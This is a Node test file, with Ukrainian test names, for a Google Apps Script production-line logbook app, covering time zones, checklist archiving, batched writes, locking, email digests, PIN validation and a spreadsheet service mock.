      return JSON.stringify({ status: b.status.L1, rules: b.rules, ev: P.rows('events').slice(0, 2), ch: P.rows('checks'),
        wk: P.rows('works'), ln: P.rows('lines'), rl: P.rows('rules') });
    };
    const before = snap();
    const cur = P.row('lines', 'L1')['Стан з'].toISOString();
    P.ok(P.admin('settings_save', { values: { tz: 'Europe/Warsaw' } }));
    assert.equal(P.I.spreadsheet.timeZone(), 'Europe/Warsaw');
    assert.equal(P.row('lines', 'L1')['Стан з'].toISOString(), cur);
    assert.equal(P.row('rules', 'R1')['Відлік від дати'].toISOString(), '2026-08-31T21:00:00.000Z');
    assert.equal(P.row('events', 'e1')['Час'].toISOString(), P.iso(-95 * MIN));
    assert.equal(P.row('checks', 'c1')['Розпочато'].toISOString(), P.iso(-70 * MIN));
    assert.equal(E.cell(4, E.col('Час')), 'вчора ввечері');
    assert.deepEqual(E.formulas(), [{ row: 5, col: E.col('Час'), formula: '=NOW()' }]);
    const after = JSON.parse(snap()), was = JSON.parse(before);
    assert.deepEqual(after.ev, was.ev);
    assert.deepEqual(after.ch, was.ch);
    assert.deepEqual(after.wk, was.wk);
    assert.deepEqual(after.status, was.status);
    // повтор того самого значення (клієнт повторив запит) — нічого не перезаписується
    P.I.resetCalls();
    P.ok(P.admin('settings_save', { values: { tz: 'Europe/Warsaw' } }));
    assert.equal(P.I.calls['setValues:' + SCHEMA.events.sheet] || 0, 0);
    // нові записи після зміни поясу — теж без зсуву
    P.ok(P.call('event', { id: 'e3', ts: P.iso(), line_id: 'L1', state: 'run' }));
    assert.equal(P.row('events', 'e3')['Час'].toISOString(), P.iso());
  });
});

/* ================================================================== архів */

describe('архівування старих чек-листів', () => {
  function withOld(P) {
    configure(P);
    const st = P.store(), t0 = Date.parse(NOW);
    const checks = [], answers = [];
    // 40 старих чек-листів (15…14 місяців тому) і 3 свіжі — у порядку журналу
    for (let i = 0; i < 43; i++) {
      const ts = new Date(i < 40 ? t0 - 450 * DAY + i * DAY : t0 - (43 - i) * HOUR);
      const id = (i < 40 ? 'old' : 'new') + i;
      checks.push({ id, ts, started: new Date(ts.getTime() - 10 * MIN), line_id: 'L1', occasion: 'Запуск', operator: '007', result: 'Норма', total: 1, void: false });
      answers.push({ id: 'a' + i, check_id: id, ts, line_id: 'L1', item_id: 'I1', text: 'Огородження', type: 'Так / ні', value: '0012', ok: true, void: false });
    }
    st.insert('checks', checks);
    st.insert('answers', answers);
    return { checks, answers };
  }

  test('старші за N місяців → нова таблиця-архів (значення, дати, текст «007»), з робочої — видалено', () => {
    const P = ready();
    withOld(P);
    P.ok(P.call('event', { id: 'e1', ts: P.iso(), line_id: 'L1', state: 'run' }));
    const C = P.sheet('checks'), A = P.sheet('answers');
    const cells0 = P.I.spreadsheet.cells();
    const r = J(P.G.archiveLogs(12));
    assert.equal(r.ok, true, r.message);
    assert.deepEqual(r.moved, { checks: 40, answers: 40 });
    assert.equal(r.until, '25.09.2025');
    assert.deepEqual(C.records().map((x) => x.ID), ['new40', 'new41', 'new42']);
    assert.deepEqual(A.records().map((x) => x.ID), ['a40', 'a41', 'a42']);
    assert.ok(P.I.spreadsheet.cells() < cells0, 'сітка зменшилась');
    assert.ok(r.cells < cells0);
    // архів
    const arc = P.I.spreadsheets();
    assert.equal(arc.length, 1);
    assert.equal(arc[0].name, 'Облік ліній — архів чек-листів до 25.09.2025');
    assert.equal(arc[0].timeZone(), 'Europe/Kyiv');
    assert.equal(r.url, arc[0].url);
    assert.match(r.message, /чек-листів — 40, відповідей — 40/);
    assert.deepEqual(arc[0].sheetNames(), [SCHEMA.checks.sheet, SCHEMA.answers.sheet]);
    const ac = arc[0].sheet(SCHEMA.checks.sheet), aa = arc[0].sheet(SCHEMA.answers.sheet);
    assert.deepEqual(ac.header(), C.header());
    assert.equal(ac.records().length, 40);
    assert.equal(ac.maxRows, 42, 'сітка архіву — під дані');
    assert.equal(ac.maxColumns, C.lastColumn);
    assert.equal(ac.records()[0].ID, 'old0');
    assert.equal(ac.records()[0]['Оператор'], '007', 'текст лишився текстом');
    assert.equal(aa.records()[5]['Значення'], '0012');
    assert.equal(ac.records()[0]['Завершено'].toISOString(), new Date(Date.parse(NOW) - 450 * DAY).toISOString());
    assert.equal(ac.formatAt(2, 2), 'dd.MM.yyyy HH:mm');
    // застосунок працює далі: свіжі чек-листи, новий запис — у кінець журналу
    const b = P.ok(P.call('bootstrap'));
    assert.equal(b.status.L1.state, 'run');
    assert.equal(P.ok(P.call('check_detail', { id: 'new41' })).answers.length, 1);
    P.ok(P.call('checklist', { id: 'c9', ts: P.iso(), line_id: 'L1', occasion: 'changeover', answers: START_OK }));
    assert.equal(C.records().at(-1).ID, 'c9');
    // повторний запуск — нічого старого немає, нової таблиці не створює
    const again = J(P.G.archiveLogs(12));
    assert.deepEqual(again.moved, { checks: 0, answers: 0 });
    assert.match(again.message, /Немає чек-листів, старших за/);
    assert.equal(P.I.spreadsheets().length, 1);
    assert.equal(P.I.lock.held(), false);
  });

  test('з меню: запит кількості місяців, «Скасувати», мінімум; усе журнал старий і аркуш без запасних рядків', () => {
    const P = ready({ ui: true });
    const { checks } = withOld(P);
    // без вікна (редактор / тригер) і без явної кількості місяців — нічого не робить
    P.I.ui.enable(false);
    assert.match(J(P.G.archiveLogs()).message, /Запустіть з меню таблиці/);
    P.I.ui.enable(true);
    P.I.ui.reply('', 'CANCEL');
    assert.equal(J(P.G.archiveLogs()).cancelled, true);
    P.I.ui.reply('3');
    assert.match(J(P.G.archiveLogs()).message, /не менше 6/);
    assert.equal(P.I.spreadsheets().length, 0);
    // усі 43 — старі; аркуш «Чек-листи» — рівно під дані (без запасних рядків)
    const sh = P.store().sheet_('checks');
    sh.deleteRows(checks.length + 2, sh.getMaxRows() - checks.length - 1);
    assert.equal(sh.getMaxRows(), checks.length + 1);
    P.advance(400 * DAY);
    P.I.ui.reply('');                                     // порожньо — 12 місяців
    const r = J(P.G.archiveLogs());
    assert.equal(r.ok, true, r.message);
    assert.deepEqual(r.moved, { checks: 43, answers: 43 });
    assert.match(P.I.ui.prompts.at(-1).prompt, /старші за скільки місяців/i);
    const C = P.sheet('checks');
    assert.equal(C.lastRow, 1);
    assert.equal(C.maxRows, 2, 'під заголовком лишився один очищений рядок');
    assert.equal(C.formatAt(2, C.col('Завершено')), 'dd.MM.yyyy HH:mm', 'його оформлення збережено');
    P.ok(P.call('checklist', { id: 'c9', ts: P.iso(), line_id: 'L1', occasion: 'changeover', answers: START_OK }));
    assert.deepEqual(C.records().map((x) => x.ID), ['c9']);
    assert.equal(C.validationAt(2, C.col('Анульовано')).type, 'CHECKBOX');
  });
});

/* ================================================================== пакет: читання хвоста журналу */

describe('пакет записів: хвіст журналу читається раз на виконання', () => {
  function bigLog(P, n = 3000) {
    configure(P);
    P.save('lines', { id: 'L2', name: 'Етикетувальна лінія №2' });
    const st = P.store(), t0 = Date.parse(NOW) - n * 10 * MIN, rows = [];
    for (let i = 0; i < n; i++) {
      rows.push({ id: 'h' + i, ts: new Date(t0 + i * 10 * MIN), line_id: i % 2 ? 'L1' : 'L2', state: i % 3 ? 'Працює' : 'Простій',
        prev_state: i % 3 === 1 ? 'Простій' : 'Працює', cum_h: i / 6, starts: i, void: false, created: new Date(t0 + i * 10 * MIN) });
    }
    st.insert('events', rows);
    P.ok(P.admin('recompute'));
  }
  const evOps = (P, from, n, pref) => Array.from({ length: n }, (_, i) => ({ op_id: pref + i, action: 'event', id: pref + i,
    ts: P.iso((from + i) * MIN), line_id: i % 3 ? 'L1' : 'L2', state: ['run', 'stop', 'setup'][i % 3], reason: 'Перерва' }));

  test('20 подій (як черга планшета): кількість читань не залежить від кількості операцій', () => {
    const P = ready();
    bigLog(P);
    P.I.resetCalls();
    const r1 = P.ok(P.call('batch', { ops: evOps(P, 1, 1, 'x') }));
    assert.ok(r1.results[0].ok);
    const ev = SCHEMA.events.sheet;
    const one = P.I.calls.getValues, oneCells = P.I.calls.cellsRead, oneEv = P.I.calls['getValues:' + ev];
    P.advance(30 * MIN);
    P.I.resetCalls();
    const r = P.ok(P.call('batch', { ops: evOps(P, -25, 20, 'y') }));
    assert.ok(r.results.every((x) => x.ok), JSON.stringify(r.results.filter((x) => !x.ok)));
    // заголовок і порції за тиждень (вікно ядра) — один раз на виконання, а не на кожну операцію
    assert.ok(P.I.calls['getValues:' + ev] <= Math.min(oneEv + 1, 6), ev + ': ' + P.I.calls['getValues:' + ev] + ' (одна операція: ' + oneEv + ')');
    assert.ok(P.I.calls.getValues <= one + 6, 'getValues: ' + P.I.calls.getValues + ' (одна операція: ' + one + ')');
    assert.ok(P.I.calls.cellsRead <= oneCells * 2, 'cellsRead: ' + P.I.calls.cellsRead + ' (одна операція: ' + oneCells + ')');
    assert.ok(P.I.calls.validation <= 3, 'перевірки даних (прапорці): ' + P.I.calls.validation);
    assert.equal(P.sheet('events').validationAt(P.sheet('events').lastRow, P.sheet('events').col('Анульовано')).type, 'CHECKBOX');
    assert.equal(P.row('events', 'y19')['Анульовано'], false);
  });

  test('результат пакета з кешем хвоста = результат без кешу (події з минулого, чек-листи, роботи, анулювання)', () => {
    const mk = (cached) => {
      const P = ready();
      bigLog(P, 1500);
      if (!cached) {
        // контроль: кожне since() / all() читає аркуш заново (як до кешу)
        const S = P.G.SheetStore.prototype, since = S.since, all = S.all;
        S.since = function (t, d) { delete this.tail_[t]; try { return since.call(this, t, d); } finally { delete this.tail_[t]; } };
        S.all = function (t) { delete this.tail_[t]; try { return all.call(this, t); } finally { delete this.tail_[t]; } };
      }
      P.advance(10 * MIN);
      const ops = evOps(P, 1, 6, 'f')                               // по черзі
        .concat(evOps(P, -95, 9, 'p'))                               // із минулого — перерахунок наступних подій
        .concat([
          { op_id: 'k1', action: 'checklist', id: 'k1', ts: P.iso(-50 * MIN), line_id: 'L1', occasion: 'changeover', answers: START_OK,
            then_event: { id: 'k1e', state: 'run' } },
          { op_id: 'w1', action: 'work', id: 'w1', ts: P.iso(-40 * MIN), line_id: 'L1', rule_id: 'R1', work_type: 'to' },
          { op_id: 'r1', action: 'reading', id: 'r1', meter_id: 'M1', value: 120, ts: P.iso(-35 * MIN) },
          { op_id: 'd1', action: 'event', id: 'f2', ts: P.iso(2 * MIN), line_id: 'L1', state: 'stop' },  // дублікат
          // анулювання в тому ж виконанні: перераховує рядки, щойно змінені попередніми операціями
          { op_id: 'v1', action: 'void', table: 'events', id: 'p3', note: 'помилка' },
          { op_id: 'v2', action: 'void', table: 'events', id: 'p4', note: 'помилка' },
          { op_id: 'p9', action: 'event', id: 'p9', ts: P.iso(-93 * MIN), line_id: 'L1', state: 'run' },
          { op_id: 'v3', action: 'void', table: 'events', id: 'f1', note: 'помилка' },
          { op_id: 'v4', action: 'void', table: 'works', id: 'w1', note: 'помилка' }
        ]);
      const res = P.ok(P.admin('batch', { ops }));
      P.ok(P.admin('void', { table: 'events', id: 'p6', note: 'помилка' }));
      P.ok(P.admin('void', { table: 'events', id: 'h1497', note: 'стара' }));
      const b = P.ok(P.admin('bootstrap'));
      const strip = (rows) => rows.map((x) => { const o = { ...x }; delete o.ID; return o; });
      return {
        res: res.results.map((x) => [x.op_id, x.ok, !!x.duplicate, x.error || '']),
        status: b.status, due: b.due, units: b.units, meters: b.meters,
        events: P.rows('events'), lines: P.rows('lines'), checks: P.rows('checks'), works: P.rows('works'),
        rules: P.rows('rules'), readings: P.rows('readings'), answers: strip(P.rows('answers'))
      };
    };
    const a = J(mk(true)), b = J(mk(false));
    assert.ok(a.res.every((x) => x[1]), JSON.stringify(a.res));
    for (const k of Object.keys(b)) assert.deepEqual(a[k], b[k], k);
  });
});

/* ================================================================== давні записи */

describe('давні записи журналів: перегляд і анулювання без читання всього журналу (findBy)', () => {
  // days днів історії двох ліній (як у журналах — за часом): події, чек-листи з відповідями
  function history(P, days) {
    configure(P);
    P.save('lines', { id: 'L2', name: 'Етикетувальна лінія №2' });
    const st = P.store(), end = Date.parse(NOW) - DAY, ev = [], ch = [], an = [];
    const S = LABELS.state;
    for (let d = days; d >= 1; d--) {
      const day = end - d * DAY;
      ['L1', 'L2'].forEach((L, li) => {
        const cts = new Date(day + li * MIN), cid = 'c' + d + L;
        ch.push({ id: cid, ts: cts, started: cts, line_id: L, occasion: LABELS.occasion[d % 2 ? 'start' : 'end'], operator: 'Олена',
          result: LABELS.check_result.ok, total: 6, failed: 0, void: false, created: cts });
        for (let k = 1; k <= 6; k++) {
          an.push({ id: cid + '-' + k, check_id: cid, ts: cts, line_id: L, item_id: 'I' + k, text: 'Пункт ' + k, type: LABELS.item_type.check,
            value: 'ok', ok: true, void: false });
        }
      });
      [[1, S.run], [4, S.stop], [5, S.run], [9, S.off]].forEach(([h, state], k) => ['L1', 'L2'].forEach((L, li) => {
        const ts = new Date(day + h * HOUR + li * MIN);
        ev.push({ id: 'e' + d + L + k, ts, line_id: L, state, void: false, created: ts });
      }));
    }
    st.insert('checks', ch);
    st.insert('answers', an);
    st.insert('events', ev);
    P.ok(P.admin('recompute'));
  }
  function measure(P, fn) {
    P.I.resetCalls();
    const r = fn();
    return { r, reads: P.I.calls.getValues || 0, cells: P.I.calls.cellsRead || 0 };
  }
  const AGES = [30, 150, 390];
  // перегляд і анулювання давніх записів; withFind = false — сховище без findBy (ядро читає вікно / весь журнал)
  function scenario(withFind) {
    const P = ready();
    history(P, 400);
    if (!withFind) P.G.SheetStore.prototype.findBy = undefined;
    const m = {};
    for (const d of AGES) {
      const id = 'c' + d + 'L1', ts = P.row('checks', id)['Завершено'].toISOString();
      for (const [k, extra] of [['detail', {}], ['detail+ts', { ts }]]) {
        m[k + d] = measure(P, () => P.ok(P.admin('check_detail', { id, ...extra })));
        assert.equal(m[k + d].r.check.id, id);
        assert.deepEqual(m[k + d].r.answers.map((a) => a.id), [1, 2, 3, 4, 5, 6].map((n) => id + '-' + n));
      }
      // «Завершення» (без перерахунку) і «Запуск» (перерахунок позначок запусків після нього); подія «Простій»
      m['void end' + d] = measure(P, () => P.ok(P.admin('void', { table: 'checks', id, note: 'помилка' })));
      m['void start' + d] = measure(P, () => P.ok(P.admin('void', { table: 'checks', id: 'c' + (d + 1) + 'L1', note: 'помилка' })));
      m['void event' + d] = measure(P, () => P.ok(P.admin('void', { table: 'events', id: 'e' + d + 'L11', note: 'помилка' })));
    }
    const sheets = {};
    for (const t of ['lines', 'events', 'checks', 'answers', 'rules', 'units']) sheets[t] = P.rows(t);
    return { P, m, sheets: J(sheets) };
  }

  test('check_detail і анулювання давнього чек-листа / події: кількість читань не залежить від віку запису', () => {
    const a = scenario(true), b = scenario(false);
    // результат той самий, що й без findBy
    for (const t of Object.keys(b.sheets)) assert.deepEqual(a.sheets[t], b.sheets[t], t);
    const P = a.P, rows = (t) => P.sheet(t).lastRow - 1;
    assert.equal(rows('answers'), 4800);
    const d0 = AGES[0];
    for (const k of ['detail', 'detail+ts', 'void end', 'void start', 'void event']) {
      const reads = AGES.map((d) => a.m[k + d].reads);
      assert.ok(reads.every((x) => x === reads[0]), k + ': getValues ' + reads.join(' / ') + ' за віку ' + AGES.join(' / ') + ' дн.');
      assert.ok(reads[0] <= 18, k + ': getValues ' + reads[0]);
    }
    for (const d of AGES) {
      // перегляд і анулювання без перерахунку: стовпці пошуку (ID чек-листа, ID) + кілька рядків, а не журнали
      for (const k of ['detail', 'detail+ts', 'void end']) {
        const c = a.m[k + d].cells;
        assert.ok(c <= rows('answers') + rows('checks') + 400, k + d + ': cellsRead ' + c);
      }
      assert.ok(a.m['void end' + d].reads <= a.m['detail' + d].reads, 'позначки анулювання — без пошуку рядків');
    }
    // контроль: без findBy давній запис коштує в рази більше клітинок
    const last = AGES[AGES.length - 1];
    assert.ok(b.m['detail+ts' + last].cells > 5 * a.m['detail+ts' + last].cells,
      b.m['detail+ts' + last].cells + ' vs ' + a.m['detail+ts' + last].cells);
    assert.ok(b.m['detail' + d0].cells > 4 * a.m['detail' + d0].cells, 'без ts — увесь журнал відповідей');
  });
});

/* ================================================================== блокування */

describe('блокування (LockService)', () => {
  test('інший процес тримає блокування → LOCKED для запису; читання працює', () => {
    const P = ready();
    configure(P);
    P.I.lock.hold();
    const n0 = P.I.lock.attempts.length;
    const r = P.call('event', { id: 'k1', ts: P.iso(), line_id: 'L1', state: 'run' });
    assert.equal(r.ok, false);
    assert.equal(r.error, 'LOCKED');
    assert.equal(r.message, LinesCore.ERR_MSG.LOCKED);
    assert.equal(P.I.lock.attempts.at(-1).timeoutMs, 25000);
    assert.equal(P.call('batch', { ops: [] }).error, 'LOCKED');
    assert.equal(P.admin('settings_save', { values: { company: 'X' } }).error, 'LOCKED');
    const n1 = P.I.lock.attempts.length;
    assert.equal(P.ok(P.call('bootstrap')).ok, true);
    assert.equal(P.ok(P.call('dashboard')).ok, true);
    assert.equal(P.I.lock.attempts.length, n1, 'читання не бере блокування');
    assert.equal(J(P.G.dailyJob()).error, 'LOCKED');
    assert.equal(J(P.G.refreshPlan()).error, 'LOCKED');
    assert.equal(P.rows('events').length, 0);
    P.I.lock.release();
    assert.ok(P.I.lock.attempts.length > n0);
    P.ok(P.call('event', { id: 'k1', ts: P.iso(), line_id: 'L1', state: 'run' }));
    assert.equal(P.rows('events').length, 1);
    assert.equal(P.I.lock.held(), false);
    assert.ok(P.I.calls.flush > 0, 'SpreadsheetApp.flush перед звільненням');
  });

  test('помилка всередині запису звільняє блокування', () => {
    const P = ready();
    configure(P);
    const E = P.sheet('events');
    // збій сховища посеред запису
    P.G.SheetStore.prototype.insert = function () { throw new Error('boom'); };
    const r = P.call('event', { id: 'z1', ts: P.iso(), line_id: 'L1', state: 'run' });
    assert.equal(r.error, 'SERVER_ERROR');
    assert.equal(P.I.lock.held(), false);
    assert.equal(E.lastRow, 1);
  });
});

/* ================================================================== вихідний код */

describe('Server.gs: вихідний код', () => {
  test('верхній рівень — лише var / function (і методи SheetStore); чужу таблицю відкриває лише readStaffRef_; немає неіснуючих сервісів', () => {
    const code = SERVER_SRC.replace(/\/\*[\s\S]*?\*\//g, '').replace(/(^|[^:'"\\])\/\/.*$/gm, '$1');
    const top = code.split('\n').filter((l) => /^\S/.test(l) && !/^(var |function |SheetStore\.prototype\.\w+ = function|\}|\s*$)/.test(l));
    assert.deepEqual(top, []);
    // верхній рівень не звертається до LinesCore (порядок файлів Core.gs / Server.gs не важливий)
    assert.ok(!code.split('\n').some((l) => /^var .*LinesCore/.test(l)));
    assert.ok(!/UrlFetchApp|HtmlService|DriveApp|GmailApp|Session\.getActiveUser/.test(code));
    assert.ok(!/\?\.|\?\?/.test(code), 'без optional chaining / nullish');
    // довідник персоналу: єдине відкриття чужої таблиці — openById у readStaffRef_ (і лише читання: getValues)
    assert.deepEqual(code.match(/SpreadsheetApp\.open\w*\(/g), ['SpreadsheetApp.openById(']);
    const fn = (name) => {
      const at = code.indexOf('\nfunction ' + name + '(');
      assert.ok(at >= 0, name);
      return code.slice(at, code.indexOf('\n}\n', at));
    };
    const reader = fn('readStaffRef_');
    assert.ok(reader.includes('SpreadsheetApp.openById('));
    assert.doesNotMatch(reader, /setValue|setValues|clear|deleteRow|insertSheet|appendRow|setNote/);
    // рядки довідника ніде не логуються й не повертаються: у readStaffRef_ у журнал іде лише текст помилки
    assert.deepEqual(reader.match(/console\.\w+\([^\n]*/g), ["console.warn('Довідник персоналу не відкрито: ' + why);"]);
    // секрет підпису не потрапляє ні в журнал, ні у вікна, ні у відповіді: змінна з ним згадується лише в authSecret_ / gasEnv_
    assert.doesNotMatch(fn('showSecrets'), /AUTH_SECRET|authSecret_|secret\b/);
    for (const line of code.split('\n')) {
      if (/console\.|say_\(|alert\(/.test(line)) assert.doesNotMatch(line, /\bsecret\b|authSecret_\(|\.pin\b|req\.pin|_ref\b/, line.trim());
    }
  });

  test('appsscript.json: пояс, V8, веб-застосунок, дозволи (spreadsheets — таблиця-архів і читання довідника персоналу)', () => {
    const m = JSON.parse(readFileSync(fileURLToPath(new URL('../apps-script/appsscript.json', import.meta.url)), 'utf8'));
    assert.equal(m.timeZone, 'Europe/Kyiv');
    assert.equal(m.runtimeVersion, 'V8');
    assert.equal(m.exceptionLogging, 'STACKDRIVER');
    assert.deepEqual(m.webapp, { executeAs: 'USER_DEPLOYING', access: 'ANYONE_ANONYMOUS' });
    assert.deepEqual(m.oauthScopes.slice().sort(), [
      'https://www.googleapis.com/auth/script.container.ui',
      'https://www.googleapis.com/auth/script.scriptapp',
      'https://www.googleapis.com/auth/script.send_mail',
      'https://www.googleapis.com/auth/spreadsheets'
    ]);
    // SpreadsheetApp.create — лише в архівуванні (з меню); чужа таблиця відкривається лише для читання довідника
    // (той самий дозвіл spreadsheets — маніфест від версії 1.1 не змінився)
    const code = SERVER_SRC.replace(/\/\*[\s\S]*?\*\//g, '');
    assert.deepEqual(code.match(/SpreadsheetApp\.create\(/g), ['SpreadsheetApp.create(']);
    assert.deepEqual(code.match(/SpreadsheetApp\.openBy\w+\(/g), ['SpreadsheetApp.openById(']);
  });
});

/* ================================================================== рецензія 4 */

describe('рецензія 4: звіт, відлік рядків із таблиці, PIN керівника, пояс, тексти', () => {
  test('щоденний звіт не пішов (ліміт Gmail) → LAST_DAILY не ставиться, щогодинна задача повторює; без отримувачів — ні', () => {
    const P = ready();                                   // 25.09 09:00 за Києвом
    configure(P);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com', digest_mode: 'always' } }));
    const digests = () => P.I.mails.filter((m) => /звіт за/.test(m.subject));
    P.I.mailQuota(0);
    let r = J(P.G.dailyJob());
    assert.equal(r.digest, 'error');
    assert.equal(r.retry, true);
    assert.equal(P.I.properties().LAST_DAILY, undefined, 'день не позначено — звіт не надіслано');
    P.advance(HOUR);
    r = J(P.G.hourlyJob());
    assert.equal(r.daily.digest, 'error', 'ще раз спробувала');
    assert.equal(P.rows('notices').filter((n) => /^digest:/.test(n['Ключ'])).length, 1, 'та сама помилка — один рядок журналу');
    P.I.mailQuota(100);
    P.advance(HOUR);
    r = J(P.G.hourlyJob());
    assert.equal(r.daily.digest, 'sent');
    assert.equal(digests().length, 1);
    assert.equal(P.I.properties().LAST_DAILY, '2026-09-25');
    P.advance(HOUR);
    assert.equal(J(P.G.hourlyJob()).daily, undefined);
    // без отримувачів повтор марний: день позначається, помилка — в журналі
    P.ok(P.admin('settings_save', { values: { manager_emails: '' } }));
    P.advance(DAY);
    r = J(P.G.dailyJob());
    assert.equal(r.digest, 'error');
    assert.equal(r.retry, false);
    assert.equal(P.I.properties().LAST_DAILY, '2026-09-26');
  });

  test('регламент, доданий прямо в таблицю без «Відлік від дати», отримує відлік уже з першого читання (bootstrap)', () => {
    const P = ready();
    configure(P);
    const st = P.store();
    st.insert('rules', [{ id: 'R7', line_id: 'L1', title: 'Огляд кожні 10 днів', interval_days: 10, active: true }]);
    const due1 = P.ok(P.call('bootstrap')).due.find((d) => d.rule_id === 'R7');
    assert.equal(due1.status, 'ok');
    const base = P.row('rules', 'R7')['Відлік від дати'];
    assert.ok(base instanceof Date || base, 'відлік записано в таблицю після першого читання');
    assert.equal(new Date(P.store().all('rules').find((r) => r.id === 'R7').base_date).toISOString(), P.iso());
    P.advance(3 * DAY);
    const due2 = P.ok(P.call('bootstrap')).due.find((d) => d.rule_id === 'R7');
    assert.equal(due2.criteria[0].used, 3, 'відлік не «їде» за кожним оновленням планшета');
    assert.equal(due2.summary, 'залишилось 7 дн.');
    // зайняте блокування: читання працює, відлік — наступного разу
    st.insert('rules', [{ id: 'R8', line_id: 'L1', title: 'Ще огляд', interval_days: 10, active: true }]);
    P.I.lock.hold();
    assert.equal(P.ok(P.call('bootstrap')).ok, true);
    assert.equal(P.I.lock.attempts.at(-1).timeoutMs, 3000, 'коротке очікування, не 25 с');
    P.I.lock.release();
    assert.equal(P.store().all('rules').find((r) => r.id === 'R8').base_date, '');
    P.ok(P.call('bootstrap'));
    assert.ok(P.store().all('rules').find((r) => r.id === 'R8').base_date);
    const n = P.I.lock.attempts.length;
    P.ok(P.call('bootstrap'));
    assert.equal(P.I.lock.attempts.length, n, 'усе вже записано — читання без блокування');
  });

  test('ADMIN_PIN не з 4–8 цифр → попередження в setup і «Показати токен і PIN»; пробіли довкола PIN не заважають', () => {
    const P = ready();
    configure(P);
    const props = P.G.PropertiesService.getScriptProperties();
    props.setProperty('ADMIN_PIN', 'admin2026');
    let r = J(P.G.setup());
    assert.match(r.message, /ADMIN_PIN\) має складатися з 4–8 цифр/);
    assert.match(J(P.G.showSecrets()).message, /має складатися з 4–8 цифр/);
    props.setProperty('ADMIN_PIN', ' 482913 ');
    assert.doesNotMatch(J(P.G.setup()).message, /4–8 цифр/);
    assert.equal(P.post({ action: 'admin_check', token: P.token, device: 'К', admin: '482913' }).ok, true);
  });

  test('пояс скрипту Europe/Kiev = Europe/Kyiv: setup не просить міняти appsscript.json', () => {
    const P = project({ tz: 'Europe/Kiev' });
    const r = J(P.G.setup());
    assert.doesNotMatch(r.message, /пояс скрипту/);
    const Q = project({ tz: 'Europe/Warsaw' });
    assert.match(J(Q.G.setup()).message, /пояс скрипту \(Europe\/Warsaw\) відрізняється/);
  });

  test('тексти для розгортання: setup — з відкритого Server.gs; екран планшета названо так, як у майстрі', () => {
    const P = ready();
    const msg = J(P.G.showSecrets()).message;
    assert.match(msg, /«Google-таблиця підприємства» → «Далі» → вставте «Адреса веб-застосунку \(\/exec\)» і «Токен доступу»/);
    assert.doesNotMatch(msg, /Налаштування пристрою|робота з Google-таблицею/);
    assert.doesNotMatch(SERVER_SRC, /робота з Google-таблицею/);
    assert.match(SERVER_SRC, /Відкрийте файл Server\.gs/);
    const app = readFileSync(fileURLToPath(new URL('../assets/app.js', import.meta.url)), 'utf8');
    for (const s of ['Google-таблиця підприємства', 'Адреса веб-застосунку (/exec)', 'Токен доступу', 'Перевірити зв’язок']) {
      assert.ok(app.includes(s), 'у майстрі є «' + s + '»');
    }
  });
});

/* ================================================================== v1.2: gas-mock — кілька таблиць, блокування */

describe('gas-mock: інші таблиці (openById / openByUrl) і блокування одного виконання', () => {
  test('addSpreadsheet → openById / openByUrl; значення як є; правки; невідомий id, без доступу, видалено — помилки як у справжнього сервісу', () => {
    const { globals: g, inspect: I } = createGasMock({ now: NOW });
    const when = new Date('2026-01-02T10:00:00Z');
    const book = I.addSpreadsheet({ id: 'BOOK_one-1', name: 'Довідник (тест)', sheets: { People: [['emp_id', 'PIN', 'Дата'], ['E-1', '0427', when], ['E-2', 2468, '']], Other: [['x']] } });
    assert.equal(book.id, 'BOOK_one-1');
    assert.equal(book.url, 'https://docs.google.com/spreadsheets/d/BOOK_one-1/edit');
    assert.deepEqual(book.sheetNames(), ['People', 'Other']);
    assert.equal(book.access(), true);
    const ss = g.SpreadsheetApp.openById('BOOK_one-1');
    assert.equal(ss.getId(), 'BOOK_one-1');
    assert.equal(ss.getName(), 'Довідник (тест)');
    assert.notEqual(ss.getId(), g.SpreadsheetApp.getActiveSpreadsheet().getId(), 'це не основна таблиця');
    const v = ss.getSheetByName('People').getDataRange().getValues();
    assert.equal(v.length, 3);
    assert.equal(v[1][1], '0427', 'рядок лишається рядком (нуль на початку)');
    assert.equal(v[2][1], 2468, 'число — числом');
    assert.equal(v[1][2].toISOString(), when.toISOString(), 'дата — датою');
    assert.equal(v[2][2], '');
    assert.equal(ss.getSheetByName('Немає такого'), null);
    assert.equal(I.calls.openById, 1);
    // openByUrl: посилання з /d/<id>, старе ?key=
    assert.equal(g.SpreadsheetApp.openByUrl(book.url + '#gid=0').getId(), 'BOOK_one-1');
    assert.equal(g.SpreadsheetApp.openByUrl('https://docs.google.com/spreadsheets/ccc?key=BOOK_one-1').getId(), 'BOOK_one-1');
    assert.throws(() => g.SpreadsheetApp.openByUrl('https://example.com/not-a-sheet'), /Invalid argument: url/);
    assert.equal(I.calls.openByUrl, 2);
    // основна таблиця — теж за id
    assert.equal(g.SpreadsheetApp.openById(I.spreadsheet.id).getId(), I.spreadsheet.id);
    // помилки справжнього сервісу
    assert.throws(() => g.SpreadsheetApp.openById('NO_SUCH_BOOK'), /Document NO_SUCH_BOOK is missing \(perhaps it was deleted, or you don't have read access\?\)/);
    assert.throws(() => g.SpreadsheetApp.openById('це не id'), /Unexpected error while getting the method or property openById on object SpreadsheetApp/);
    assert.throws(() => g.SpreadsheetApp.openById(42), /don't match the method signature|signature/i);
    book.setAccess(false);
    assert.throws(() => g.SpreadsheetApp.openById('BOOK_one-1'), /You do not have permission to access the requested document/);
    assert.throws(() => g.SpreadsheetApp.openByUrl(book.url), /You do not have permission/);
    book.setAccess(true);
    // правки «власника довідника»: вміст аркуша, перейменування, видалення аркуша
    book.setSheet('People', [['emp_id'], ['E-9']]);
    assert.deepEqual(J(g.SpreadsheetApp.openById('BOOK_one-1').getSheetByName('People').getDataRange().getValues()), [['emp_id'], ['E-9']]);
    book.setSheet('Новий', [['a', 'b']]);
    book.renameSheet('People', 'Люди');
    assert.deepEqual(book.sheetNames(), ['Люди', 'Other', 'Новий']);
    assert.equal(ss.getSheetByName('People'), null);
    assert.equal(ss.getSheetByName('Люди').getLastRow(), 2);
    book.removeSheet('Other');
    assert.deepEqual(book.sheetNames(), ['Люди', 'Новий']);
    assert.throws(() => book.removeSheet('Other'), /немає аркуша/);
    assert.throws(() => book.setSheet('Зламаний', [[{ a: 1 }]]), /рядок, число, логічне або Date/);
    // перелік і пошук
    assert.deepEqual(I.spreadsheets().map((b) => b.id), ['BOOK_one-1']);
    assert.equal(I.spreadsheetById('BOOK_one-1').name, 'Довідник (тест)');
    assert.equal(I.spreadsheetById('NO_SUCH_BOOK'), null);
    assert.throws(() => I.addSpreadsheet({ id: 'BOOK_one-1' }), /уже є/);
